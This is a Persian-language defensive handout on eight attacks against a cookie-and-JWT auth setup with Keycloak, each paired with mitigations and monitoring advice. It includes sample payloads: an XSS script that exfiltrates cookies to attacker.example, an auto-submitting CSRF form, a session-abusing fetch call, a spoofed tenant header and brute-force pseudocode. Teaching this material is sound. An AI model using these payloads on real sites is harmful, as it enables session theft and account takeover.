<div dir="rtl">
جزوه عملی حملات روی معماری Auth
مدل: UI خودت + Backend Proxy + HttpOnly Cookie + JWT + Keycloak
1) حمله XSS
این حمله چیست؟

(XSS) یعنی مهاجم بتواند داخل مرورگر کاربر، کد جاوااسکریپت خودش را اجرا کند.

این حمله معمولاً وقتی رخ می‌دهد که:

ورودی کاربر را بدون sanitize رندر کنی
از dangerouslySetInnerHTML استفاده کنی
HTML خام از بیرون بگیری و مستقیم نمایش دهی
مثال واقعی سناریو

فرض کن توی پنل کاربری، کاربر می‌تواند برای پروفایلش bio بنویسد.

مثلاً مهاجم این را ذخیره می‌کند:

<script>
fetch("https://attacker.example/steal?c=" + document.cookie)
</script>

اگر فرانت‌اند تو این bio را بدون sanitize رندر کند، اسکریپت اجرا می‌شود.

مهاجم دقیقاً چه کار می‌کند؟
قدم‌ها:
یک ورودی پیدا می‌کند که بتواند داخلش HTML/JS وارد کند
payload مخرب را آنجا ذخیره می‌کند
منتظر می‌ماند کاربر یا ادمین آن صفحه را باز کند
کد داخل مرورگر قربانی اجرا می‌شود
اگر token قابل خواندن باشد، آن را می‌دزدد
یا اگر token قابل خواندن نباشد، از session قربانی برای زدن request استفاده می‌کند
ضعف دقیق کجاست؟

ضعف در اینجاست:

ورودی کاربر → بدون پاکسازی → رندر در DOM

یعنی مشکل اصلی:

Output Encoding ضعیف
Sanitize نکردن HTML
CSP نداشتن
سرور چه چیزی می‌بیند؟

اگر HttpOnly نداشته باشی، ممکن است سرور چیزی نفهمد؛ چون token از مرورگر دزدیده می‌شود و بعداً از جای دیگری استفاده می‌شود.

اگر HttpOnly داشته باشی، مهاجم شاید نتواند cookie را بخواند، ولی هنوز می‌تواند از session قربانی request بزند. در این حالت سرور می‌بیند:

requestهای معتبر
با cookie واقعی کاربر
از browser واقعی کاربر

یعنی از دید سرور، انگار خود کاربر کار را انجام داده.

چرا حمله موفق می‌شود؟

چون browser به جاوااسکریپتی که داخل همان origin اجرا شده اعتماد می‌کند.

اگر اسکریپت مخرب داخل context سایت تو اجرا شود:

به DOM دسترسی دارد
می‌تواند request بزند
اگر cookie HttpOnly نباشد، می‌تواند cookie را هم بخواند
اگر HttpOnly باشد چه می‌شود؟
خوب:
document.cookie دیگر token را نشان نمی‌دهد
دزدیدن مستقیم cookie سخت‌تر می‌شود
بد:
مهاجم هنوز می‌تواند request بزند:
fetch("/api/delete-account", { method: "POST", credentials: "include" })

چون browser خودش cookie را attach می‌کند.

پس:

HttpOnly جلوی token theft را تا حدی می‌گیرد، ولی جلوی session abuse را کامل نمی‌گیرد.

mitigation دقیق
در frontend
هرگز HTML خام کاربر را مستقیم render نکن
از dangerouslySetInnerHTML فقط اگر مجبور شدی و بعد از sanitize
از کتابخانه sanitize مثل DOMPurify استفاده کن
همه outputها را escape کن
در backend
Content-Security-Policy ست کن
فقط scriptهای trusted مجاز باشند
inline scriptها را تا جای ممکن ببند
نمونه CSP
Content-Security-Policy:
  default-src 'self';
  script-src 'self';
  object-src 'none';
  base-uri 'self';
  frame-ancestors 'none';
لاگ و مانیتورینگ

XSS را همیشه مستقیم در لاگ application نمی‌بینی. ولی نشانه‌ها:

inputهای مشکوک شامل <script>
payloadهای HTML غیرعادی در bio/comment/profile fields
افزایش ناگهانی requestهای حساس از browserهای واقعی
CSP violation reports
خلاصه دفاعی

اگر این سه‌تا را درست نکنی، XSS تو را می‌گاید:

sanitize
output encoding
CSP
2) حمله CSRF
این حمله چیست؟

(CSRF) یعنی مهاجم کاری کند که browser کاربر، بدون اینکه خود کاربر بفهمد، یک request معتبر به سایت تو بزند.

این حمله وقتی خطرناک می‌شود که:

auth با cookie باشد
browser cookie را خودکار attach کند
backend هیچ CSRF protection نداشته باشد
مثال واقعی سناریو

کاربر داخل سایت تو login کرده.
بعد می‌رود یک سایت مخرب.

داخل سایت مخرب این فرم هست:

<form action="https://your-app.com/api/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>
document.forms[0].submit();
</script>

اگر browser cookie را خودکار بفرستد و backend CSRF check نداشته باشد، درخواست اجرا می‌شود.

مهاجم دقیقاً چه کار می‌کند؟
قدم‌ها:
یک endpoint حساس پیدا می‌کند
می‌بیند که auth با cookie است
یک HTML page یا form مخرب می‌سازد
قربانی را وادار می‌کند آن صفحه را باز کند
browser قربانی request را به سایت تو می‌فرستد
cookie هم خودکار attach می‌شود
backend چون cookie معتبر می‌بیند، عملیات را انجام می‌دهد
ضعف دقیق کجاست؟

ضعف در این است:

Backend فقط cookie را کافی می‌داند

یعنی هیچ چیزی بررسی نمی‌شود که:

آیا request واقعاً از frontend خودت آمده؟
آیا کاربر عمداً این action را زده؟
آیا anti-CSRF token وجود دارد یا نه؟
سرور چه چیزی می‌بیند؟

سرور می‌بیند:

cookie معتبر است
endpoint درست صدا زده شده
session واقعی است

پس اگر CSRF defense نداشته باشی، سرور فکر می‌کند request قانونی است.

چرا حمله موفق می‌شود؟

چون cookie-based auth یک خاصیت دارد:

browser خودش cookie را attach می‌کند.

و این دقیقاً چیزی است که CSRF از آن سوءاستفاده می‌کند.

mitigation دقیق
روش 1 — SameSite

cookie را این‌طوری ست کن:

response.set_cookie(
    key="access_token",
    value=token,
    httponly=True,
    secure=True,
    samesite="Lax",
)

یا برای حساس‌تر:

samesite="Strict"
روش 2 — CSRF Token

یک token جدا بساز:

داخل cookie یا response بده
frontend باید آن را در header بفرستد
backend باید تطبیق دهد

مثلاً:

X-CSRF-Token: abc123
روش 3 — چک کردن Origin/Referer

برای requestهای حساس:

Origin
Referer

را validate کن

لاگ و مانیتورینگ

نشانه‌ها:

عملیات حساس از pageهای غیرمنتظره
mismatch در Origin
تعداد زیاد POST/DELETE از sessionهای عادی
CSRF validation failures
خلاصه دفاعی

اگر cookie-based auth داری و CSRF protection نداری، نصف راه هک شدی.

3) حمله MITM
این حمله چیست؟

(MITM) یعنی مهاجم بین کاربر و سرور قرار بگیرد و ترافیک را بخواند یا دستکاری کند.

مثال واقعی سناریو

کاربر روی Wi-Fi عمومی است.
اگر سایت تو با HTTP کار کند یا جایی TLS درست enforce نشده باشد، مهاجم می‌تواند request و response را ببیند.

مثلاً login request:

POST /auth/login
Content-Type: application/json

{
  "username": "javid",
  "password": "${KEYCLOAK_PASSWORD}"
}

اگر این روی HTTP باشد، فاتحه.

مهاجم دقیقاً چه کار می‌کند؟
قدم‌ها:
روی شبکه مشترک قرار می‌گیرد
traffic را sniff می‌کند
request لاگین یا cookie را می‌بیند
credential یا token را سرقت می‌کند
خودش بعداً از آن استفاده می‌کند
ضعف دقیق کجاست؟

ضعف اینجاست:

HTTPS اجباری نیست
cookie با Secure=True ست نشده
HSTS نداری
سرور چه چیزی می‌بیند؟

سرور معمولاً چیزی نمی‌فهمد.
چون requestها معتبرند.
توکن یا credential در مسیر دزدیده شده، نه داخل server.

چرا حمله موفق می‌شود؟

چون traffic رمزنگاری نشده یا downgrade شده.

mitigation دقیق
اجباری:
فقط HTTPS
redirect همه HTTPها به HTTPS
HSTS فعال
cookie:
response.set_cookie(
    ...,
    secure=True,
)
HSTS:
Strict-Transport-Security: max-age=31536000; includeSubDomains
لاگ و مانیتورینگ

نشانه مستقیم کم است، ولی:

loginهای موفق از IPهای عجیب بعد از یک شبکه عمومی
reuse شدن session
رفتار غیرعادی بعد از login
4) Refresh Token Abuse
این حمله چیست؟

اگر refresh token لو برود، مهاجم می‌تواند بارها access token جدید بگیرد.

سناریوی واقعی

فرض کن refresh token:

مدت طولانی اعتبار دارد
rotate نمی‌شود
در storage ناامن نگه‌داری می‌شود

مهاجم آن را یک‌بار به دست می‌آورد و هر وقت access token تمام شد، جدید می‌گیرد.

مهاجم دقیقاً چه کار می‌کند؟
قدم‌ها:
refresh token را از browser/app/log نشت می‌دهد
به endpoint refresh می‌فرستد
access token جدید می‌گیرد
دوباره و دوباره این کار را می‌کند
ضعف دقیق کجاست؟
refresh token rotation نداری
refresh token را server-side track نمی‌کنی
TTL خیلی طولانی است
logout revoke واقعی ندارد
سرور چه چیزی می‌بیند؟

سرور می‌بیند:

refresh request معتبر
token از نظر ساختار درست است
issuance جدید طبیعی به نظر می‌رسد

مگر اینکه reuse detection داشته باشی.

چرا حمله موفق می‌شود؟

چون refresh token خودش credential بلندمدت است.

mitigation دقیق
1) Refresh Rotation

هر بار refresh شد:

refresh token قبلی باطل شود
refresh token جدید صادر شود
2) Reuse Detection

اگر refresh token قدیمی دوباره استفاده شد:

کل session را invalidate کن
3) TTL کوتاه‌تر

refresh token بی‌نهایت عمر نداشته باشد

4) ذخیره امن

در browser:

ترجیحاً HttpOnly cookie
لاگ و مانیتورینگ
چند refresh پشت‌سرهم برای یک user
refresh از IP/device متفاوت
reuse شدن refresh token قدیمی
refresh spike
5) شکست Tenant Isolation
این حمله چیست؟

در سیستم multi-tenant، کاربر نباید بتواند tenant دیگری را بخواند یا تغییر دهد.

سناریوی واقعی

اگر backend این‌طوری باشد:

tenant = request.headers.get("X-Tenant")

مهاجم می‌فرستد:

GET /api/audits
X-Tenant: other-company
Authorization: Bearer valid_token

اگر backend به header اعتماد کند، data leak رخ می‌دهد.

مهاجم دقیقاً چه کار می‌کند؟
قدم‌ها:
می‌فهمد tenant از request می‌آید
مقدار tenant را عوض می‌کند
درخواست را به tenant دیگر می‌فرستد
اگر filterها درست نباشند، داده tenant دیگر را می‌گیرد
ضعف دقیق کجاست؟
اعتماد به tenant ورودی از client
enforce نکردن tenant از JWT
نداشتن server-side tenant scoping
سرور چه چیزی می‌بیند؟

سرور یک request کاملاً عادی می‌بیند، مگر اینکه logic درست داشته باشد.

چرا حمله موفق می‌شود؟

چون trust boundary را خراب کردی.

Tenant چیزی نیست که client تعیین کند.
Tenant باید از identity معتبر بیاید.

mitigation دقیق
قانون طلایی:

tenant را فقط از JWT / principal / server-side mapping بگیر

مثلاً:

groups
tenant_claim
org mapping
نه از:
header
body
query param
queryها:

همیشه tenant filter server-side enforce شود

لاگ و مانیتورینگ
درخواست tenant mismatch
تلاش برای دسترسی cross-tenant
audit log روی denied cross-tenant actions
6) Brute Force Login
این حمله چیست؟

مهاجم تعداد زیادی username/password را امتحان می‌کند تا credential درست را پیدا کند.

سناریوی واقعی

مهاجم اسکریپت می‌زند:

for p in passwords.txt:
  POST /auth/login { username: "javid", password: p }
مهاجم دقیقاً چه کار می‌کند؟
username معتبر پیدا می‌کند
wordlist می‌سازد
endpoint login را spam می‌کند
اگر rate limit یا lock نداشته باشی، بالاخره می‌زند
ضعف دقیق کجاست؟
rate limit نداری
account lock نداری
CAPTCHA یا anomaly detection نداری
error messageها زیادی دقیق‌اند
سرور چه چیزی می‌بیند؟
login fail زیاد
از IP یا device مشخص
برای username مشخص
mitigation دقیق
rate limit روی login
account lock موقت
exponential backoff
generic error message
optional MFA
لاگ و مانیتورینگ
failed login spike
many attempts per account
many attempts per IP
credential stuffing pattern
7) Token Replay
این حمله چیست؟

مهاجم یک token معتبر را می‌گیرد و دوباره از آن استفاده می‌کند.

سناریوی واقعی

مهاجم access token را از جایی بدست آورده:

log
localStorage
proxy capture
leaked client

بعد همان token را از دستگاه خودش می‌فرستد.

مهاجم دقیقاً چه کار می‌کند؟
token را کپی می‌کند
request با همان Bearer token می‌زند
تا وقتی expire نشده، استفاده می‌کند
ضعف دقیق کجاست؟
token leakage
عمر زیاد access token
binding نداشتن token به client context
سرور چه چیزی می‌بیند؟

requestهای معتبر با token معتبر.
سرور لزوماً نمی‌فهمد replay بوده مگر:

anomaly detection
IP/device inconsistency
jti tracking
mitigation دقیق
access token کوتاه‌عمر
secure storage
optional jti tracking
DPoP / token binding در سیستم‌های پیشرفته
device anomaly checks
لاگ و مانیتورینگ
همان token از چند IP
همان token از چند user-agent
access از geography غیرعادی
8) Session Fixation / Bad Cookie Config
این حمله چیست؟

اگر cookie config ضعیف باشد، مهاجم می‌تواند session handling را دست‌کاری کند یا attack surface را زیاد کند.

مثال ضعف

اگر cookie را این‌طوری بزنی:

response.set_cookie("access_token", token)

بدون:

httponly=True
secure=True
samesite=...

تو عملاً دفاعت را نصفه رها کردی.

مهاجم دقیقاً چه کار می‌کند؟

بسته به ضعف:

cookie theft
CSRF abuse
insecure transport abuse
mitigation دقیق
response.set_cookie(
    key="access_token",
    value=token,
    httponly=True,
    secure=True,
    samesite="Lax",
    path="/",
)

و برای refresh token:

cookie جدا
path محدودتر
TTL متفاوت
جمع‌بندی خیلی مهم
اگر بخوام همه بحث را در یک جمله جمع کنم:
هر جا:
JS بتواند credential را بخواند → XSS خطرناک است
browser خودش credential را بفرستد → CSRF خطرناک است
client tenant را تعیین کند → multi-tenant leak خطرناک است
token بلندمدت و قابل reuse باشد → replay و persistence خطرناک است
چک‌لیست دفاعی پایه
HttpOnly=True
Secure=True
SameSite=Lax/Strict
HTTPS everywhere
CSP
sanitize output
CSRF protection
refresh rotation
tenant فقط از JWT
JWT validation کامل
rate limiting
audit log + anomaly detection
</div>